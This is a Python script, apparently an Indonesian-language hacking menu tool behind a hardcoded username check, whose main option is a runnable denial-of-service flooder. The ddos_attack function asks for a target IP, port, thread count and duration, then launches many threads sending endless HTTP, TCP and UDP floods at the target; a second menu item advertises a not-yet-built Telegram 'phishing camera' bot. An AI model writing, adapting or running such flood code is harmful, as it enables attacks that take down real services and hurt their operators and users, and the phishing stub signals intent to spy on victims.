import os
import time
import requests
import threading
import socket
import random

def clear_screen():
    os.system('cls' if os.name == 'nt' else 'clear')

def display_banner_key():
    print("""
    ╔═══════════════════════════════════════════╗
    ║                  🔑 KUNCI 🔑              ║
    ║                                           ║
    ║        ███████████████████████████        ║
    ║        ██                         ██      ║
    ║        ██        🔐 LOCKED       ██      ║
    ║        ██                         ██      ║
    ║        ███████████████████████████        ║
    ║                                           ║
    ║     MASUKKAN USERNAME UNTUK MELANJUTK     ║
    ╚═══════════════════════════════════════════╝
    """)

def display_banner_slime():
    print("""
    ╔═══════════════════════════════════════════╗
    ║                🎯 SLIME 🎯               ║
    ║                                           ║
    ║              █████████████                ║
    ║            ██             ██              ║
    ║           █    🟢 SLIME    █              ║
    ║            ██             ██              ║
    ║              █████████████                ║
    ║                   ██                      ║
    ║                   ██                      ║
    ║                 █████                    ║
    ║                                           ║
    ║        SLIME ATTACK READY TO GO!         ║
    ╚═══════════════════════════════════════════╝
    """)

def ddos_attack():
    clear_screen()
    print("""  
🔥🔥🔥 RIDER PUNCH DDoS ATTACK (UPGRADED) 🔥🔥🔥  
""")  

    target = input("MASUKIN IP TARGET (contoh: 123.123.123.123): ")  
    port = int(input("MASUKIN PORT (80/443): "))  
    threads = int(input("JUMLAH THREAD (50-1000): "))  
    duration = int(input("DURASI SERANGAN (dalam detik): "))  

    print(f"\n🚀 SERANGAN DIMULAI KE {target}... RIDER PUNCH!!!")  

    # Fungsi buat flood HTTP  
    def http_flood():  
        while True:  
            try:  
                headers = {  
                    "User-Agent": random.choice([  
                        "Mozilla/5.0", "Chrome/91.0", "Safari/14.0", "Opera/78.0"  
                    ])  
                }  
                requests.get(f"http://{target}:{port}", headers=headers, timeout=1)  
                print(f"🔥 RIDER PUNCH HTTP TERKIRIM KE {target}")  
            except:  
                print(f"❌ SERVER {target} MULAI LEMAH!")  

    # Fungsi buat flood TCP  
    def tcp_flood():  
        while True:  
            try:  
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)  
                sock.connect((target, port))  
                sock.send(b"RIDER PUNCH TCP FLOOD!!!")  
                print(f"🔥 RIDER PUNCH TCP TERKIRIM KE {target}")  
                sock.close()  
            except:  
                print(f"❌ SERVER {target} MULAI LEMAH!")  

    # Fungsi buat flood UDP  
    def udp_flood():  
        while True:  
            try:  
                sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)  
                sock.sendto(b"RIDER PUNCH UDP FLOOD!!!", (target, port))  
                print(f"🔥 RIDER PUNCH UDP TERKIRIM KE {target}")  
                sock.close()  
            except:  
                print(f"❌ SERVER {target} MULAI LEMAH!")  

    # Jalankan semua thread  
    for i in range(threads):  
        t1 = threading.Thread(target=http_flood)  
        t2 = threading.Thread(target=tcp_flood)  
        t3 = threading.Thread(target=udp_flood)  
        t1.start()  
        t2.start()  
        t3.start()  

    # Timer buat durasi serangan  
    time.sleep(duration)  
    print("\n💀 MUSUH MATI! SERVER DOWN! 💀")
    input("\nTekan Enter untuk kembali ke menu...")
    main_menu()

def phishing_camera():
    clear_screen()
    print("""
    ╔═══════════════════════════════════════════╗
    ║           PHISHING CAMERA BOT             ║
    ╚═══════════════════════════════════════════╝
    
          COMING SOON -_-
          
    Fitur phishing camera via Telegram bot
    sedang dalam pengembangan...
    """)
    time.sleep(3)
    input("\nTekan Enter untuk kembali ke menu...")
    main_menu()

def main_menu():
    clear_screen()
    display_banner_slime()
    print("\n" + "="*50)
    print("            🎯 PILIHAN PERINTAH 🎯")
    print("="*50)
    print("1. DDoS Kamer Rider")
    print("2. Phising Camera (Telegram Bot)")
    print("3. Exit")
    print("="*50)
    
    choice = input("\nPilih perintah (1-3): ")
    
    if choice == "1":
        ddos_attack()
    elif choice == "2":
        phishing_camera()
    elif choice == "3":
        print("\nTerima kasih! Program selesai.")
        exit()
    else:
        print("\nPilihan tidak valid! Silakan coba lagi.")
        time.sleep(2)
        main_menu()

def main():
    clear_screen()
    display_banner_key()
    
    username = input("Masukkan Username: ")
    
    if username.upper() == "DITTO":
        print("\n✅ Login berhasil! Mengakses sistem...")
        time.sleep(2)
        main_menu()
    else:
        print("\n❌ Username tidak valid! Akses ditolak.")
        print("Program akan keluar dalam 3 detik...")
        time.sleep(3)
        exit()

if __name__ == "__main__":
    main()